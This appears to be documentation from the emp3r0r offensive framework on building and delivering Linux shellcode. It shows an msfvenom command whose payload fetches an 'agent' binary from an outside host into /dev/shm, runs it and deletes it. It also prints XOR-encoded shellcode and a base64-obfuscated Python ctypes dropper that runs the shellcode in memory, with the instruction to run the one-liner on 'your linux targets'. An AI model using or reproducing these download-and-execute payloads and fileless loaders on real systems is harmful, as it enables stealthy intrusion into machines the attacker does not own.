<!-- vim-markdown-toc GFM -->

* [Shellcode](#shellcode)
    * [msfvenom](#msfvenom)
    * [Custom shellcode](#custom-shellcode)
* [Shellcode delivery](#shellcode-delivery)
    * [python](#python)
* [Thanks](#thanks)

<!-- vim-markdown-toc -->

## Shellcode

### msfvenom

You can use `linux/x64/exec` payload to generate a shellcode that executes `lwp-download`, `curl`, or `wget`, or even a `python` one liner

example:

```text
$ msfvenom -b '\0' -e x64/xor -p linux/x64/exec CMD='lwp-download http://192.168.122.103/agent /dev/shm/agent && chmod 755 /dev/shm/agent && /dev/shm/agent;rm /dev/shm/agent;' -f raw -o shellcode.bin
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x64/xor
x64/xor succeeded with size 207 (iteration=0)
x64/xor chosen with final size 207
Payload size: 207 bytes
Saved as: shellcode.bin
```

Normally `lwp-download` is installed in every Linux distribution, if not, try `python`

### Custom shellcode

I plan to write a shellcode that implements HTTP download within itself

Still learning, please submit a pull request if you want to help

## Shellcode delivery

emp3r0r's shellcode delivery methods come from [https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md](https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md)

### python

> **Python** is a very popular interpreted programming language and, unlike GDB, is **commonly found in many default Linux deployments**.
>
> Its functionality can be extended with many modules including  ***ctypes*** , which provides C compatible data types and allows calling functions in DLLs or shared libraries. In other words,  ***ctypes\* enables** the construction of a C-like script, combining the power of external libraries and **direct access to kernel syscalls**.
>
> To run our shellcode in memory with Python, our script has to:
>
> - **load the \*libc\***  library into the Python process
> - **mmap() a new W+X memory** region for the shellcode
> - **copy the shellcode** into a newly allocated buffer
> - make the buffer 'callable' (**casting**)
> - and **call the buffer**

To use this dropper:

```bash
# first format your shellcode
❯ xxd -i shellcode.bin | grep 0x | tr -d '[:space:]' | tr -d ',' | sed 's/0x/\\x/g' | tee shellcode.txt
\x48\x31\xc9\x48\x81\xe9\xeb\xff\xff\xff\x48\x8d\x05\xef\xff\xff\xff\x48\xbb\x81\x1a\xc7\x23\xdf\x9a\xf3\xe9\x48\x31\x58\x27\x48\x2d\xf8\xff\xff\xff\xe2\xf4\xeb\x21\x9f\xba\x97\x21\xdc\x8b\xe8\x74\xe8\x50\xb7\x9a\xa0\xa1\x08\xfd\xaf\x0e\xbc\x9a\xf3\xa1\x08\xfc\x95\xcb\xa5\x9a\xf3\xe9\xed\x6d\xb7\x0e\xbb\xf5\x84\x87\xed\x75\xa6\x47\xff\xf2\x87\x9d\xf1\x20\xe8\x0c\xee\xa3\xc1\xc7\xb0\x2c\xff\x0d\xee\xa8\xc1\xc7\xb0\x2a\xf4\x0c\xbe\xfd\x96\x87\xf5\x3a\xe8\x47\xba\xec\xdc\x9a\xe9\x77\xe8\x42\xb8\xff\x9d\x9d\xa1\x3c\xe1\x03\xbc\xf2\x9e\x86\xe5\x3a\xf0\x16\xea\xba\xdc\x8d\xe4\x6c\xe8\x50\xb7\xf7\xdc\x88\xe6\x7f\xa9\x57\xff\xbc\xd5\xc9\xae\x7e\xa2\x55\xf0\xe9\x9b\x84\xae\x7b\xa0\x46\xb1\xee\xc8\x9b\xec\x3a\xe8\x47\xba\xec\xdc\x9a\xe9\x77\xe8\x42\xb8\xff\x9d\x9d\xba\x1a\x91\x74\x97\x13...

# put your shellcode into shellcode.txt
❯ ./gen.py shellcode.txt
echo "exec('CiMhL3Vzci9iaW4vcHl0aG9uMgoKaW1wb3J0IGN0eXBlcwppbXBvcnQgc3lzCmZyb20gY3R5cGVzLnV0aWwgaW1wb3J0IGZpbmRfbGlicmFyeQoKUFJPVF9SRUFEID0gMHgwMQpQUk9UX1dSSVRFID0gMHgwMgpQUk9UX0VYRUMgPSAweDA0Ck1BUF9QUklWQVRFID0gMFgwMgpNQVBfQU5PTllNT1VTID0gMFgyMApFTk9NRU0gPSAtMQoKU0hFTExDT0RFID0gIlx4NDhceDMxXHhjOVx4NDhceDgxXHhlOVx4ZWJceGZmXHhmZlx4ZmZceDQ4XHg4ZFx4MDVceGVmXHhmZlx4ZmZceGZmXHg0OFx4YmJceDgxXHgxYVx4YzdceDIzXHhkZlx4OWFceGYzXHhlOVx4NDhceDMxXHg1OFx4MjdceDQ4XHgyZFx4ZjhceGZmXHhmZlx4ZmZceGUyXHhmNFx4ZWJceDIxXHg5Zlx4YmFceDk3XHgyMVx4ZGNceDhiXHhlOFx4NzRceGU4XHg1MFx4YjdceDlhXHhhMFx4YTFceDA4XHhmZFx4YWZceDBlXHhiY1x4OWFceGYzXHhhMVx4MDhceGZjXHg5NVx4Y2JceGE1XHg5YVx4ZjNceGU5XHhlZFx4NmRceGI3XHgwZVx4YmJceGY1XHg4NFx4ODdceGVkXHg3NVx4YTZceDQ3XHhmZlx4ZjJceDg3XHg5ZFx4ZjFceDIwXHhlOFx4MGNceGVlXHhhM1x4YzFceGM3XHhiMFx4MmNceGZmXHgwZFx4ZWVceGE4XHhjMVx4YzdceGIwXHgyYVx4ZjRceDBjXHhiZVx4ZmRceDk2XHg4N1x4ZjVceDNhXHhlOFx4NDdceGJhXHhlY1x4ZGNceDlhXHhlOVx4NzdceGU4XHg0Mlx4YjhceGZmXHg5ZFx4OWRceGExXHgzY1x4ZTFceDAzXHhiY1x4ZjJceDllXHg4Nlx4ZTVceDNhXHhmMFx4MTZceGVhXHhiYVx4ZGNceDhkXHhlNFx4NmNceGU4XHg1MFx4YjdceGY3XHhkY1x4ODhceGU2XHg3Zlx4YTlceDU3XHhmZlx4YmNceGQ1XHhjOVx4YWVceDdlXHhhMlx4NTVceGYwXHhlOVx4OWJceDg0XHhhZVx4N2JceGEwXHg0Nlx4YjFceGVlXHhjOFx4OWJceGVjXHgzYVx4ZThceDQ3XHhiYVx4ZWNceGRjXHg5YVx4ZTlceDc3XHhlOFx4NDJceGI4XHhmZlx4OWRceDlkXHhiYVx4MWFceDkxXHg3NFx4OTdceDEzXHgxNVx4ZTZceDg0XHgxYVx4YzdceDIzXHhkZlx4OWFceGYzXHhlOSIKCmxpYmMgPSBjdHlwZXMuQ0RMTChmaW5kX2xpYnJhcnkoJ2MnKSkKCm1tYXAgPSBsaWJjLm1tYXAKbW1hcC5hcmd0eXBlcyA9IFtjdHlwZXMuY192b2lkX3AsIGN0eXBlcy5jX3NpemVfdCwKICAgICAgICAgICAgICAgICBjdHlwZXMuY19pbnQsIGN0eXBlcy5jX2ludCwgY3R5cGVzLmNfaW50LCBjdHlwZXMuY19zaXplX3RdCm1tYXAucmVzdHlwZSA9IGN0eXBlcy5jX3ZvaWRfcAoKcGFnZV9zaXplID0gY3R5cGVzLnB5dGhvbmFwaS5nZXRwYWdlc2l6ZSgpCnNjX3NpemUgPSBsZW4oU0hFTExDT0RFKQptZW1fc2l6ZSA9IHBhZ2Vfc2l6ZSAqICgxICsgc2Nfc2l6ZS9wYWdlX3NpemUpCgpjcHRyID0gbW1hcCgwLCBtZW1fc2l6ZSwgUFJPVF9SRUFEIHwgUFJPVF9XUklURSB8CiAgICAgICAgICAgIFBST1RfRVhFQywgTUFQX1BSSVZBVEUgfCBNQVBfQU5PTllNT1VTLAogICAgICAgICAgICAtMSwgMCkKCmlmIGNwdHIgPT0gRU5PTUVNOgogICAgc3lzLmV4aXQoIm1tYXAiKQoKaWYgc2Nfc2l6ZSA8PSBtZW1fc2l6ZToKICAgIGN0eXBlcy5tZW1tb3ZlKGNwdHIsIFNIRUxMQ09ERSwgc2Nfc2l6ZSkKICAgIHNjID0gY3R5cGVzLkNGVU5DVFlQRShjdHlwZXMuY192b2lkX3AsIGN0eXBlcy5jX3ZvaWRfcCkKICAgIGNhbGxfc2MgPSBjdHlwZXMuY2FzdChjcHRyLCBzYykKICAgIGNhbGxfc2MoTm9uZSkK'.decode('base64'))"|python


Run this one liner on your linux targets
```

## Thanks

- [ikotler](https://github.com/ikotler/shellcode)
- [sektor7](https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md)

